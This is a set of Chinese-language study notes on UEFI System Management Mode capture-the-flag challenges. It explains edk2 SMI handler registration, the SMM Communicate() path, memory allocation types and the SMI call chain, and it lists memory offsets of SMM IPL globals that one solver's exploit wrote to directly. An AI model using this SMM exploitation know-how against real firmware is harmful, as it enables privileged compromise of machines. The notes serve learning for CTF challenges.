对于一些全局变量来说**,其guid是始终固定的**

常见的如下(基于edk2)

| name | guid |
| --- | --- |
| gEfiSmmCommunicationProtocolGuid | 0x32c3c5ac65db949d4cbd9dc6c68ed8e2 |
|  |  |
|  |

## 与SMM通信

一般uefi题目都会有两个关键的文件,分别是

1. 前面提到的UEFIshell驱动处理程序,其是一个普通的uefi驱动程序,处于ring 0
2. 以及一个运行在SMM状态下的模块(可能需要从OVMF.fd中提取)

我们真正需要关心的其实就是两者之间的交互

对于后者,其在执行时一般都会有运行类似这样一段代码注册一个要执行的处理程序(SMI handler)

```c
Status = gSmst->SmiHandlerRegister (
                  SmmCowsayHandler,
                  &gEfiSmmCowsayCommunicationGuid,
                  &DispatchHandle
                  );
```

当 SMI 发生时，EDK2 注册的 SMI 处理程序会遍历已注册处理程序的链接列表，并选择合适的处理程序来运行。

**第二个参数就是指向这个handler的guid的指针**,经常能用上

`SmiHandlerRegister`声明如下

```c
EFI_STATUS
EFIAPI
SmiHandlerRegister (
  IN  EFI_SMM_HANDLER_ENTRY_POINT2  Handler,
  IN  CONST EFI_GUID                *HandlerType  OPTIONAL,
  OUT EFI_HANDLE                    *DispatchHandle
  )
{
  SMI_HANDLER  *SmiHandler;
  SMI_ENTRY    *SmiEntry;
  LIST_ENTRY   *List;

  if ((Handler == NULL) || (DispatchHandle == NULL)) {
    return EFI_INVALID_PARAMETER;
  }

  SmiHandler = AllocateZeroPool (sizeof (SMI_HANDLER));
  if (SmiHandler == NULL) {
    return EFI_OUT_OF_RESOURCES;
  }

  SmiHandler->Signature  = SMI_HANDLER_SIGNATURE;
  SmiHandler->Handler    = Handler;
  SmiHandler->CallerAddr = (UINTN)RETURN_ADDRESS (0);

  if (HandlerType == NULL) {
    //
    // This is root SMI handler
    //
    SmiEntry = &mRootSmiEntry;
  } else {
    //
    // None root SMI handler
    //
    SmiEntry = SmmCoreFindSmiEntry ((EFI_GUID *)HandlerType, TRUE);
    if (SmiEntry == NULL) {
      return EFI_OUT_OF_RESOURCES;
    }
  }

  List = &SmiEntry->SmiHandlers;

  SmiHandler->SmiEntry = SmiEntry;
  InsertTailList (List, &SmiHandler->Link);

  *DispatchHandle = (EFI_HANDLE)SmiHandler;

  return EFI_SUCCESS;
}
```

---

对于前者其一般使用`EFI_SMM_COMMUNICATION_PROTOCOL`协议提供的`Communicate()`方法与一个smm交流

在递归套娃后`EFI_SMM_COMMUNICATION_PROTOCOL`其实就是下面这个结构体,其只有一个成员`Communicate`

```c
struct _EFI_MM_COMMUNICATION_PROTOCOL {
  EFI_MM_COMMUNICATE    Communicate;
};
```

`EFI_MM_COMMUNICATE`的定义没找着,但根据一些线索,我们能够知道他是一个函数指针

常见的其被初始化为

```c
**/
EFI_STATUS
EFIAPI
SmmCommunicationCommunicate (
  IN CONST EFI_SMM_COMMUNICATION_PROTOCOL  *This,
  IN OUT VOID                              *CommBuffer,
  IN OUT UINTN                             *CommSize OPTIONAL
  )
{
  EFI_STATUS                  Status;
  EFI_SMM_COMMUNICATE_HEADER  *CommunicateHeader;
  BOOLEAN                     OldInSmm;
  UINTN                       TempCommSize;

  //
  // Check parameters
  //
  if (CommBuffer == NULL) {
    return EFI_INVALID_PARAMETER;
  }

  CommunicateHeader = (EFI_SMM_COMMUNICATE_HEADER *)CommBuffer;

  if (CommSize == NULL) {
    TempCommSize = OFFSET_OF (EFI_SMM_COMMUNICATE_HEADER, Data) + CommunicateHeader->MessageLength;
  } else {
    TempCommSize = *CommSize;
    //
    // CommSize must hold HeaderGuid and MessageLength
    //
    if (TempCommSize < OFFSET_OF (EFI_SMM_COMMUNICATE_HEADER, Data)) {
      return EFI_INVALID_PARAMETER;
    }
  }

  //
  // If not already in SMM, then generate a Software SMI
  //
  if (!gSmmCorePrivate->InSmm && gSmmCorePrivate->SmmEntryPointRegistered) {
    //
    // Put arguments for Software SMI in gSmmCorePrivate
    //
    gSmmCorePrivate->CommunicationBuffer = CommBuffer;
    gSmmCorePrivate->BufferSize          = TempCommSize;

    //
    // Generate Software SMI
    //
    Status = mSmmControl2->Trigger (mSmmControl2, NULL, NULL, FALSE, 0);
    if (EFI_ERROR (Status)) {
      return EFI_UNSUPPORTED;
    }

    //
    // Return status from software SMI
    //
    if (CommSize != NULL) {
      *CommSize = gSmmCorePrivate->BufferSize;
    }

    return gSmmCorePrivate->ReturnStatus;
  }
```

- 第一个参数是指向这个`EFI_SMM_COMMUNICATION_PROTOCOL`的指针
- 第二个参数一般是一个`EFI_SMM_COMMUNICATE_HEADER`指针

  ```c
  typedef struct {
    EFI_GUID             HeaderGuid;
    UINTN                MessageLength;
    UINT8                Data[ANYSIZE_ARRAY];
  }   EFI_SMM_COMMUNICATE_HEADER;
  ```

  - `HeaderGuid`

    Allows for disambiguation of the message format. Type *EFI_GUID* is defined in *InstallProtocolInterface()* .
  - `MessageLength`

    Describes the size of *Data* (in bytes) and does not include the size of the header.
  - `Data`

    Designates an array of bytes that is *MessageLength* in size
- 第三个参数是size,一般不需要特意指定为NULL即可

该函数将消息复制到全局变量中**并触发软件 SMI 来处理它**。该消息包含我们想要通信的SMM处理程序的GUID，进入SMM时在已注册处理程序的链表中搜索该GUID。

---

所以,一般这类题目都需要着重分析题目SMM程序注册的handler

## 内存分配

bootservices中有这两个指针**AllocatePages**与**AllocatePool**都可以用于分配内存

> AllocatePages
>
> Allocates pages of a particular type.

**Summary**

Allocates memory pages from the system.

**Prototype**

```
typedef
EFI_STATUS
(EFIAPI *EFI_ALLOCATE_PAGES) (
   IN EFI_ALLOCATE_TYPE                   Type,
   IN EFI_MEMORY_TYPE                     MemoryType,
   IN UINTN                               Pages,
   IN OUT EFI_PHYSICAL_ADDRESS            *Memory
   );
```

**Parameters**

- Type

  The type of allocation to perform. See “Related Definitions.”
- MemoryType

  The type of memory to allocate. The type EFI_MEMORY_TYPE is defined in “Related Definitions” below. These memory types are also described in more detail in [Memory Type Usage before ExitBootServices()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#memory-type-usage-before-exitbootservices), and [Memory Type Usage after ExitBootServices()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#memory-type-usage-after-exitbootservices) . Normal allocations (that is, allocations by any UEFI application) are of type EfiLoaderData. *MemoryType* values in the range 0x70000000..0x7FFFFFFF are reserved for OEM use. *MemoryType* values in the range 0x80000000..0xFFFFFFFF are reserved for use by UEFI OS loaders that are provided by operating system vendors.
- Pages

  The number of contiguous 4 KiB pages to allocate.
- Memory

  Pointer to a physical address. On input, the way in which the address is used depends on the value of *Type*. See “Description” for more information. On output the address is set to the base of the page range that was allocated. See “Related Definitions.”

**NOTE**: UEFI Applications, UEFI Drivers, and UEFI OS Loaders *must not allocate memory of types* EfiReservedMemoryType, EfiMemoryMappedIO, *and* EfiUnacceptedMemoryType.

**Related Definitions**

```c
//******************************************************
//EFI_ALLOCATE_TYPE
//******************************************************
// These types are discussed in the "Description" section below.
typedef enum {
   AllocateAnyPages,
   AllocateMaxAddress,
   AllocateAddress,
   MaxAllocateType
} EFI_ALLOCATE_TYPE;

//******************************************************
//EFI_MEMORY_TYPE
//******************************************************
// These type values are discussed in Memory Type Usage before ExitBootServices()  and  Memory Type Usage after ExitBootServices().
typedef enum {
   EfiReservedMemoryType,
   EfiLoaderCode,
   EfiLoaderData,
   EfiBootServicesCode,
   EfiBootServicesData,
   EfiRuntimeServicesCode,
   EfiRuntimeServicesData,
   EfiConventionalMemory,
   EfiUnusableMemory,
   EfiACPIReclaimMemory,
   EfiACPIMemoryNVS,
   EfiMemoryMappedIO,
   EfiMemoryMappedIOPortSpace,
   EfiPalCode,
   EfiPersistentMemory,
   EfiUnacceptedMemoryType,
   EfiMaxMemoryType
} EFI_MEMORY_TYPE;

//******************************************************
//EFI_PHYSICAL_ADDRESS
//******************************************************
typedef UINT64 EFI_PHYSICAL_ADDRESS;
```

**Description**

The AllocatePages() function allocates the requested number of pages and returns a pointer to the base address of the page range in the location referenced by *Memory*. The function scans the memory map to locate free pages. When it finds a physically contiguous block of pages that is large enough and also satisfies the allocation requirements of *Type*, it changes the memory map to indicate that the pages are now of type *MemoryType*.

In general, UEFI OS loaders and UEFI applications should allocate memory (and pool) of type EfiLoaderData. UEFI boot service drivers must allocate memory (and pool) of type EfiBootServicesData. UREFI runtime drivers should allocate memory (and pool) of type EfiRuntimeServicesData (although such allocation can only be made during boot services time).

Allocation requests of *Type* AllocateAnyPages allocate any available range of pages that satisfies the request. On input, the address pointed to by *Memory* is ignored.

Allocation requests of *Type* *AllocateMaxAddress* allocate any available range of pages whose uppermost address is less than or equal to the address pointed to by *Memory* on input.

Allocation requests of *Type* AllocateAddress allocate pages at the address pointed to by *Memory* on input.

**NOTE**: *UEFI drivers and UEFI applications that are not targeted for a specific implementation must perform memory allocations for the following runtime types using AllocateAnyPages address mode:*

```c
EfiACPIReclaimMemory,
EfiACPIMemoryNVS,
EfiRuntimeServicesCode,
EfiRuntimeServicesData,
EfiReservedMemoryType.
```

**Status Codes Returned**

| EFI_SUCCESS | The requested pages were allocated. |
| --- | --- |
| EFI_OUT_OF_RESOURCEST | The pages could not be allocated. |
| EFI_INVALID_PARAMETER | *Type* is not AllocateAnyPages or AllocateMaxAddress or AllocateAddress |
| EFI_INVALID_PARAMETER | *MemoryType* is in the range EfiMaxMemoryType..0x6FFFFFFF. |
| EFI_INVALID_PARAMETER | *MemoryType* is EfiPersistentMemoryType or EfiUnacceptedMemory. |
| EFI_INVALID_PARAMETER | *Memory* is NULL. |
| EFI_NOT_FOUND | The requested pages could not be found. |

---

> AllocatePool
>
> Allocates a pool of a particular type.

**Summary**

Allocates pool memory.

**Prototype**

```
typedef
EFI_STATUS
(EFIAPI  *EFI_ALLOCATE_POOL) (
   IN EFI_MEMORY_TYPE            PoolType,
   IN UINTN                      Size,
   OUT VOID                      **Buffer
   );
```

**Parameters**

- PoolType

  The type of pool to allocate. Type EFI_MEMORY_TYPE is defined in the [EFI_BOOT_SERVICES.AllocatePages()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#efi-boot-services-allocatepages) function description. *PoolType* values in the range 0x70000000..0x7FFFFFFF are reserved for OEM use. *PoolType* values in the range 0x80000000..0xFFFFFFFF are reserved for use by UEFI OS loaders that are provided by operating system vendors.
- Size

  The number of bytes to allocate from the pool.
- Buffer

  A pointer to a pointer to the allocated buffer if the call succeeds; undefined otherwise.

**Note:** *UEFI applications and UEFI drivers must not allocate memory of type* EfiReservedMemoryType.

**Description**

The AllocatePool() function allocates a memory region of Size bytes from memory of type *PoolType* and returns the address of the allocated memory in the location referenced by *Buffer*. This function allocates pages from EfiConventionalMemory as needed to grow the requested pool type. All allocations are eight-byte aligned.

The allocated pool memory is returned to the available pool with the [EFI_BOOT_SERVICES.FreePool()](https://uefi.org/specs/UEFI/2.10/07_Services_Boot_Services.html#id17) function.

**Status Codes Returned**

| EFI_SUCCESS | The requested number of bytes was allocated. |
| --- | --- |
| EFI_OUT_OF_RESOURCES | The pool requested could not be allocated. |
| EFI_INVALID_PARAMETER | *PoolType* is in the range EfiMaxMemoryType..0x6FFFFFFF. |
| EFI_INVALID_PARAMETER | *PoolType* is EfiPersistentMemory. |
| EFI_INVALID_PARAMETER | *Buffer* is NULL. |

---

The agent invoking the communication interface at runtime may be virtually mapped. The MM infrastructure code and handlers, on the other hand, execute in physical mode.As a result, the non- MM agent, which may be executing in the virtual-mode OS context as a result of an OS invocation of the UEFI SetVirtualAddressMap() service, should use a contiguous memory buffer with a physical address before invoking this service. If the virtual address of the buffer is used, the MM Driver may not know how to do the appropriate virtual-to-physical conversion.
在[这里](https://edk2.groups.io/g/devel/topic/30910271)讨论了这个问题，指出`EfiReservedMemoryType`, `EfiACPIMemoryNVS`或`EfiRuntimeServicesData`可以满足条件，**最后发现`EfiRuntimeServicesData`类型的内存可以让`SmmCommunication->Communicate`返回`EFI_SUCCESS`**，推测完成了与SMM的态通信，也可以结合[源码](https://github.com/tianocore/edk2/blob/3840c35e34d1c992268092b6366e26f2acc55a75/UefiCpuPkg/PiSmmCommunication/PiSmmCommunicationPei.c#L275)来具体分析。

## debugon

在qemu启动脚本中加入这一句

`-global isa-debugcon.iobase=0x402 -debugcon file:./debug.log`

之后`cat debug.log`即可获得许多调试信息

## SMRAM

SMM状态下有类似SMAP和SMEP这样的保护

其只能访问位于SMRAM的内存

否则会有检测[edk2/MdePkg/Library/SmmMemLib/SmmMemLib.c at master · tianocore/edk2 (github.com)](https://github.com/tianocore/edk2/blob/master/MdePkg/Library/SmmMemLib/SmmMemLib.c)

## SMI流程

我们一般直接交互处于DXE状态

通过SMI进入SMM后：

- 会将当前状态存在SMBASE + 0x8000 + 0x7c00，比如各个寄存器的值
- 执行SMBASE + 0x8000处的代码

SMBASE + 0x8000会被初始化为gcSmiHandlerTemplate

函数调用链：

```c
gcSmiHandlerTemplate
-> SmiRendezvous
-> BSPHandler
-> gSmmCpuPrivate->SmmCoreEntry
   SmmEntryPoint
-> SmiManage (IMAGE, GUID, CommBuffer)
```

SmiManage中最后会执行之前注册的Handler，ToySMM中是ToyMain

```c
Status             = SmiHandler->Handler (
                                   (EFI_HANDLE)SmiHandler,
                                   Context,
                                   CommBuffer,
                                   CommBufferSize
                                   );
```

- SmmEntryPoint将gSmmCorePrivate->CommunicationBuffer的数据传递给了SmiManage，**gSmmCorePrivate是个全局变量**

  ```c
  ……

     CommunicationBuffer = gSmmCorePrivate->CommunicationBuffer;
     BufferSize          = gSmmCorePrivate->BufferSize;

  ……

       } else {
         CommunicateHeader = (EFI_SMM_COMMUNICATE_HEADER *)CommunicationBuffer;
         // BufferSize was updated by the SafeUintnSub() call above.
         Status = SmiManage (
                    &CommunicateHeader->HeaderGuid,
                    NULL,
                    CommunicateHeader->Data,
                    &BufferSize
                    );
     ……

  C
  ```
- SmiManage调用SmmCoreFindSmiEntry通过HandlerType（GUID）查找之前注册的SmiHandler，调用Handler

  ```c
  EFI_STATUS
  EFIAPI
  SmiManage (
    IN     CONST EFI_GUID  *HandlerType,
    IN     CONST VOID      *Context         OPTIONAL,
    IN OUT VOID            *CommBuffer      OPTIONAL,
    IN OUT UINTN           *CommBufferSize  OPTIONAL
    )
  {
      ……

        } else {
      //
      // Non-root SMI handler
      //
      SmiEntry = SmmCoreFindSmiEntry ((EFI_GUID *)HandlerType, FALSE);

      ……

      Status             = SmiHandler->Handler (
                                         (EFI_HANDLE)SmiHandler,
                                         Context,
                                         CommBuffer,
                                         CommBufferSize
                                         );

      ……

  }

  C
  ```

gSmmCorePrivate全局变量定义在PiSmmIpl模块，被初始化为mSmmCorePrivateData

```c
SMM_CORE_PRIVATE_DATA  *gSmmCorePrivate = &mSmmCorePrivateData;
```

## 全局comm变量

在ToySMM那题的第二种exp写法中,这位师傅并不分配新的结构体然后再去调用`communicate()`,而是直接布置在全局变量中并触发(见上一小节),尽管完全可以用写法1替代,但我仍然疑惑那些变量是如何找到的

最终我在源代码中找到了这些

在`/MdeModulePkg/Core/PiSmmCore/PiSmmIpl.c#L267`

```c
//
// SMM Communication Protocol instance
//
EFI_SMM_COMMUNICATION_PROTOCOL  mSmmCommunication = {
  SmmCommunicationCommunicate
};

//
// PI 1.7 MM Communication Protocol 2 instance
//
EFI_MM_COMMUNICATION2_PROTOCOL  mMmCommunication2 = {
  SmmCommunicationMmCommunicate2
};

//
// SMM Core Private Data structure that contains the data shared between
// the SMM IPL and the SMM Core.
//
SMM_CORE_PRIVATE_DATA  mSmmCorePrivateData = {
  SMM_CORE_PRIVATE_DATA_SIGNATURE,    // Signature
  NULL,                               // SmmIplImageHandle
  0,                                  // SmramRangeCount
  NULL,                               // SmramRanges
  NULL,                               // SmmEntryPoint
  FALSE,                              // SmmEntryPointRegistered
  FALSE,                              // InSmm
  NULL,                               // Smst
  NULL,                               // CommunicationBuffer
  0,                                  // BufferSize
  EFI_SUCCESS                         // ReturnStatus
};

//
// Global pointer used to access mSmmCorePrivateData from outside and inside SMM
//
SMM_CORE_PRIVATE_DATA  *gSmmCorePrivate = &mSmmCorePrivateData;

//
// SMM IPL global variables
//
EFI_SMM_CONTROL2_PROTOCOL  *mSmmControl2;
EFI_SMM_ACCESS2_PROTOCOL   *mSmmAccess;
EFI_SMRAM_DESCRIPTOR       *mCurrentSmramRange;
BOOLEAN                    mSmmLocked = FALSE;
BOOLEAN                    mEndOfDxe  = FALSE;
EFI_PHYSICAL_ADDRESS       mSmramCacheBase;
UINT64                     mSmramCacheSize;

EFI_SMM_COMMUNICATE_HEADER                  mCommunicateHeader;
EFI_LOAD_FIXED_ADDRESS_CONFIGURATION_TABLE  *mLMFAConfigurationTable = NULL;
```

但又令我困惑的是在实际内存中,这些变量似乎并没有按照源码中的间隔排布(顺序是对的,但中间插入了许多其他变量)

不过我们也能够确定偏移,以`mSmmCommunication`偏移为0

| name | offset |
| --- | --- |
| mSmmCommunication | 0 |
| mSmmCorePrivateData | 0x70 |
| mSmmCorePrivateData.CommunicationBuffer | 0xa8 |
| mSmmCorePrivateData.BufferSize | 0xb0 |
| mCommunicateHeader.HeaderGuid | 0xf0 |
| mCommunicateHeader.MessageLength | 0x100 |
| mCommunicateHeader.Data | 0x108 |

不知道是否会受版本影响,如果不同另外调试便是
